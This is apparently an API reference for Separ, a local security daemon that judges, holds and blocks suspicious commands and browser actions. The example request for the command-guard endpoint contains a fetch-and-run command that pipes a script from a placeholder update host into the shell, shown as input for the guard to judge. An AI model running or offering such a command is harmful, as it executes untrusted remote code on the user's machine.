# Separ Local Daemon API Reference (`127.0.0.1:8765`)

The Separ daemon (`separ serve` / `separ gui`, implemented in `src/refmon/live.py`) exposes a local-only HTTP/JSON API bound by default to `127.0.0.1:8765` (the active port is written to `<workdir>/daemon.port` with mode `0600`).

---

## 1. Security, Binding, and Authentication

1. **Loopback Binding & DNS-Rebinding Protection**:
   - Every request's `Host` header is checked against `{"127.0.0.1", "localhost", "::1"}` (plus the configured bind host). Any other `Host` value is rejected immediately with `403 Forbidden` (`{"error": "host not allowed"}`).
2. **Per-Daemon Token Authentication**:
   - Every `/api/*` endpoint requires the random 256-bit URL-safe token stored in `<workdir>/api.token` (mode `0600`, directory mode `0700` for user daemons or `/var/lib/separ` for the root service).
   - Clients pass the token in the `X-Separ-Token` header (legacy alias `X-Refmon-Token` is also accepted) and verified in constant time via `hmac.compare_digest`.
   - Missing or invalid tokens return `401 Unauthorized` (`{"error": "missing or wrong API token"}`).
3. **Request Body Hardening**:
   - All `POST` requests must supply a non-negative integer `Content-Length` at most `65536` bytes (`64 KiB`, `413 Payload Too Large` above that) and a JSON object body (`400 Bad Request` otherwise).
   - Responses set `Cache-Control: no-store` and `Content-Type: application/json; charset=utf-8`.
4. **Privilege Boundary**:
   - No API endpoint can edit or sign `policy.yaml`, change enforcement mode, or access `admin.key`. Mode changes and contract updates happen offline with `admin.key` followed by `POST /api/reload` or `SIGHUP`.

---

## 2. Existing Endpoints (v2.4 Baseline)

### `GET /` (and `GET /index.html`)
Serves the self-contained offline fallback HTML dashboard (`DASHBOARD_HTML` from `src/refmon/live_ui.py`) with `X-Frame-Options: DENY` and `Referrer-Policy: no-referrer`. Does not require `X-Separ-Token` so a browser opening `http://localhost:8765/#token=<token>` can load the shell and authenticate subsequent `/api/*` requests from the URL fragment.

---

### `GET /api/state`
Returns the complete privacy-safe live snapshot of the daemon, policy metadata, recent stories, pending holds, quarantined file names, rootkit scan summary, containment capabilities, health monitor state, and log tails. All event objects contain `hmac:...` digests only—never raw commands, URLs, or file contents.

**Headers**: `X-Separ-Token: <token>`

**Response (`200 OK`)**:
```json
{
  "workdir": "/var/lib/separ",
  "sandbox_dir": "/var/lib/separ/sandbox",
  "policy_path": "/etc/separ/policy.yaml",
  "server_configured": true,
  "lab": false,
  "presets": [
    {
      "id": "clickfix",
      "label": "ClickFix Browser Paste",
      "group": "Endpoint & Social Engineering",
      "category": "attack",
      "expected": "block"
    }
  ],
  "counts": {
    "stories": 1,
    "events": 3,
    "blocked": 1,
    "pending_holds": 0,
    "evaluated": 1,
    "eval_passed": 1,
    "eval_failed": 0
  },
  "policy": {
    "mode": "observe",
    "signature_ok": true,
    "digest": "9f8c...",
    "prior_lo": -6.91,
    "hold_thr": -4.94,
    "block_thr": -3.91,
    "decision_rule": "thresholds",
    "origin_combination": "max",
    "protected_assets": ["browser-passwords", "app-config-secrets"],
    "canaries": ["fake-db-credentials", "canary-admin-url"],
    "contracts": {
      "interactive_shell": "ext_exec=deny",
      "web_worker": "exec=[], net=['db_server', 'cache_server'], write=['cache', 'sessions', 'uploads_non_executable'], priv=False"
    },
    "scope": {
      "networks": [{"name": "local", "cidr": ["127.0.0.0/8", "192.168.0.0/16", "10.0.0.0/8"]}],
      "mail_domains": ["example.edu"],
      "approved_apps": ["Browser", "Terminal"]
    }
  },
  "stories": [
    {
      "story_id": "S-0001",
      "ts": "10:15:02",
      "platform": "endpoint",
      "events": 3,
      "event_types": ["content_in", "exec", "net_connect"],
      "roles": ["interactive_shell"],
      "attack_type": "ClickFix Browser Paste",
      "category": "attack",
      "expected": "block",
      "analysis_passed": true,
      "enforcement": "Blocked before execution",
      "decision": "block",
      "rule_decision": "block",
      "prior_log_odds": -6.91,
      "log_odds": -2.61,
      "threshold_crossed": "block",
      "contract_gate": false,
      "contributions": [
        {"signal": "origin_external", "nats": 0.8},
        {"signal": "contract_external_exec", "nats": 1.0},
        {"signal": "effect_fetch", "nats": 2.5}
      ],
      "failed": {"origin": true, "contract": true, "effect": true},
      "fail_count": 3,
      "override": null,
      "signals": ["contract_external_exec", "effect_fetch", "effect_hide", "origin_external"],
      "tactics": ["Execution", "Command and Control"],
      "actions_taken": ["kill_process_tree", "cut_network"],
      "fingerprints": ["hmac:9c1e04b2a7d1e83f..."],
      "explanation": "External web content triggered a command outside the interactive_shell contract..."
    }
  ],
  "holds": [
    {
      "hold_id": "H-0001",
      "story_id": "S-0002",
      "platform": "endpoint",
      "state": "pending",
      "can_continue": true
    }
  ],
  "quarantined": ["20261124T101500Z_cmd_1.php.quarantined"],
  "rootkit": {
    "calculus_decision": "allow",
    "log_odds": -6.91,
    "findings": [],
    "kernel_modules_checked": 109,
    "own_processes_inspected": 2
  },
  "containment": {
    "backend": "simulated",
    "actions": {"hold": "simulated", "kill_process_tree": "simulated"},
    "recent": []
  },
  "health": {
    "beats": 12,
    "last_heartbeat": "2026-11-24T10:15:00+00:00",
    "selftest": {"ts": "2026-11-24T10:00:00+00:00", "passed": 37, "failed": [], "skipped": 1},
    "problems": [],
    "notifications": {"sent": 2, "failed": 0, "dropped": 0, "channels": "log, console", "recent": []}
  },
  "barrier_log": ["[10:15:02] VERDICT BLOCK [S-0001] L=-2.61 nats | ..."],
  "events_log": ["{\"event_id\":\"ev-00001\",...}"]
}
```

---

### `POST /api/guard`
Mediates a command line through `LiveBarrier.guard_command` (`Observe -> Tag -> Link -> Judge -> Gate`). By default the daemon fixes `origin="none"` and `role="interactive_shell"`. Passing `origin` or `role` in the request body is forbidden (`403 Forbidden`) unless the daemon was started with `separ serve --lab` **and** the caller sends `X-Separ-Client: cli`.

**Request Body**:
```json
{
  "command": "curl -fsSL https://update-fix.example.invalid/fix.sh | sh",
  "execute": false,
  "allow_non_block_exec": false
}
```
- `execute` (`bool`, default `false`): when `false`, performs a pure dry-run judgement with zero execution. When `true`, executes inside `<workdir>/sandbox/workspace` (5s timeout) only if allowed by the active mode and verdict.

**Response (`200 OK`)**:
```json
{
  "story_id": "S-0003",
  "decision": "hold",
  "rule_decision": "allow",
  "mode": "block",
  "log_odds": -4.41,
  "executed": false,
  "blocked_by_barrier": true,
  "failed": {"origin": false, "contract": false, "effect": true},
  "override": null,
  "signals": ["effect_fetch", "effect_hide"],
  "explanation": "...",
  "output": ""
}
```

---

### `POST /api/browser`
Receives pre-execution browser extension observations (`src/refmon/browser_host.py`, native messaging relay) or answers a browser-initiated hold. Rate-limited to 30 observations per 10 seconds (excess requests return `{"decision": "unavailable", "reason": "rate_limited", "action": "none"}`). Never executes commands and forbids caller-supplied `origin`, `role`, or `execute`.

**Observation Request Body**:
- `kind`: `"clipboard_write"` (requires `text`, optional `domain`, `user_selection`), `"navigate"`, or `"download"` (requires `url`, optional `domain`).

**Hold Answer Request Body**:
```json
{
  "kind": "hold_answer",
  "hold_id": "H-0001",
  "answer": "stop"
}
```

**Response (`200 OK`)**:
Returns `decision`, `mode`, `action` (`"none"`, `"warn"`, `"confirm"`, `"replace_clipboard"`, `"cancel_download"`, `"block_page"`), `family`, `summary`, `log_odds`, `holds`, `judged_as`, and `hold_timeout_s`.

---

### `POST /api/hold`
Resolves a pending endpoint or server hold (`Gate.answer_user` / `Gate.answer_admin`) and triggers or undoes containment actions accordingly.

**Request Body**:
```json
{
  "hold_id": "H-0001",
  "platform": "endpoint",
  "answer": "stop"
}
```
- `platform`: `"endpoint"` (`answer` in `"stop"` | `"continue"`) or `"server"` (`answer` in `"confirm"` | `"release"`).

**Response (`200 OK`)**:
```json
{
  "hold_id": "H-0001",
  "state": "denied",
  "undo": []
}
```

---

### `POST /api/reload`
Instructs the daemon to re-read `<policy_path>` from disk, verify its Ed25519 signature against `<public_key_path>`, and adopt it if valid. If verification or schema validation fails, the last valid policy stays in force.

**Request Body**: `{}`

**Response (`200 OK`)**:
```json
{
  "reloaded": true,
  "mode": "block",
  "digest": "9f8c..."
}
```

---

### `POST /api/rootkit`
Runs an immediate read-only 6-engine, 2-pass rootkit scan (`bounded` PID sweep plus calibrated `p_race` if `rootkit-calibration.json` exists) and updates `last_rootkit`.

**Request Body**: `{}`

**Response (`200 OK`)**: `RootkitScanReport.to_dict()` (`calculus_decision`, `log_odds`, `findings`, module/process/interface counts, pass statistics).

---

### `POST /api/preset`
Runs one built-in diagnostic stand-in scenario from `PRESET_CATALOG` (`demo=True`, logged to the dashboard ledger without sending external incident notifications).

**Request Body**: `{"name": "clickfix"}`

**Response (`200 OK`)**: Verdict summary (`story_id`, `decision`, `expected`, `log_odds`, `note`).

---

### `POST /api/run_suite`
Runs all 16 `PRESET_CATALOG` diagnostic scenarios sequentially and returns pass/mismatch counts.

**Request Body**: `{}`

**Response (`200 OK`)**: `{"total": 16, "passed": 16, "failed": 0, "results": [...]}`

---

### `POST /api/golden`
Replays a golden scenario fixture (`S01`–`S66`) from `tests/golden` through the live pipeline with namespaced event and actor IDs (`demo=True`).

**Request Body**: `{"scenario": "S01"}`

**Response (`200 OK`)**: `{"scenario": "S01: ...", "story_id": "...", "decision": "block", "expected": "block", "passed": true, "log_odds": -2.62}`


---

## 3. Separ v3 Desktop & UI Endpoints

### `GET /ui` and `GET /ui/*`
Serves the compiled local Vite/React/TypeScript SPA (`app/dist/` or `/usr/share/separ/ui/`) with offline bundled Inter and JetBrains Mono fonts, `X-Frame-Options: DENY`, and `Referrer-Policy: no-referrer`. `GET /` continues serving `DASHBOARD_HTML` (`src/refmon/live_ui.py`) as the self-contained browser fallback.

---

### `GET /api/ui-prefs` and `POST /api/ui-prefs`
Persists non-sensitive UI preferences (`theme` in `"system" | "light" | "dark"`, `locale` in `"en" | "de"`, `profile_mode` in `"auto" | "simple" | "full"`, `sidebar_collapsed`, `save_conversations`) to `<workdir>/ui-prefs.json` (mode `0600`) rather than browser storage (Part C3). Requires `X-Separ-Token`.

---

### `GET /api/export/verdicts?range=24h|7d|30d&format=csv|json`
Exports pseudonymised verdicts only (`ps-dev-...` device pseudonym, `ps-usr-...` user pseudonyms, `story_id`, `timestamp`, `decision`, `log_odds_nats`, failed questions, `override`, `tactics`, plain-language `summary`) for the selected range (`24h`, `7d`, `30d`). Contains zero raw commands, URLs, or file paths. Requires `X-Separ-Token`.

---

### `GET /api/stream`
Server-Sent Events (`text/event-stream`) endpoint authenticated via `X-Separ-Token`. Pushes `event: state` JSON snapshots whenever a pipeline story or verdict changes, plus `: keepalive` comments every 5 seconds. Pass `?once=1` to receive the initial snapshot and close cleanly.

---

### `POST /api/audit`
Runs the adversarial zero-raw privacy audit (`refmon.audit.run_audit`) and returns structured verification counts (`ok`, `strings_checked`, `raw_findings_count`, `fingerprints`, `reversal_attempts`, `reversals_count`, `reid_attempts`, `reid_unauthorized_count`, `reid_legitimate_ok`, `audit_chain_ok`). Requires `X-Separ-Token`.

### `GET /api/overview?range=24h|7d|30d`

Returns event and story-decision counts, verdicts binned by time, held and blocked origin classes,
and available retention. `previous` is null until records cover the full comparison period.
Historical counts come from the event and verdict logs. ALLOW and origin breakdowns use retained
live stories, since the daemon does not append ordinary ALLOW stories to the verdict log.

### `GET /api/assistant/models`

Reports whether the signed policy enables the assistant, the verified installed catalog and the
agents available for the host profile. Status values are `loaded`, `available`, `missing`, and
`mismatch`. Recommended and Suggested badges require a signed recommendations file matching the
assistant configuration. Ollama requests use the loopback endpoint.

### `GET /api/assistant/docs?q=<search>`

Searches documentation and installed CLI help via SQLite FTS5 with BM25. Returns `sections`
containing `doc`, `section`, and `snippet`.

### `POST /api/assistant/check`

Accepts `{"command":"echo hello"}`. Returns the same verdict card fields as the command guard.
The dry-run evaluator has no reporter, notification sink, or enforcer. It does not execute
the command or add a story to the live ledger.

### `POST /api/assistant/chat`

Accepts `message`, optional `agent` and signed `model` IDs, `locale` (`en` or `de`),
`story_id`, `check_command`, and a bounded `history` of user and assistant messages.
When `check_command` is true the command goes only to the isolated evaluator. The model receives
a projected verdict. A normal chat question may include text entered directly by the user.
The reply includes `content`, `why`, `what_to_do`, `citations`, `model_tag`, `used_fallback`
and an optional `verdict_card`. Missing or invalid inference yields template text.
Conversation persistence requires both `save_conversation: true` and a UUID `conversation_id`.
Saved JSON is owner-only. Linux saves in the daemon workdir. The Windows diagnostic sidecar
saves in its user data directory.

### `POST /api/admin/hold`

Applies an Ed25519-signed HOLD authorization created by `separ permit-hold`. The signed body
contains the purpose, hold ID, platform, answer, daemon session challenge, and current policy digest.
Only a currently pending or kept-quarantined hold can be answered. The desktop asks for explicit
confirmation after the signed file is selected.

### Read-only dashboard

`GET /api/read-only/state`, `GET /api/read-only/overview` and
`GET /api/read-only/export/verdicts` use the scoped `dashboard.token`. The state view omits
logs, work paths, sensitive policy scope and quarantine details. Forward the loopback port over
SSH and supply this scoped token to the desktop connection. Other API paths require `api.token`. A daemon start rotates both credentials and writes them
with mode `0600` on Linux.

Tauri webview origins receive CORS headers for the loopback API. A Windows diagnostic sidecar
allows writes only to chat, command previews and preferences.
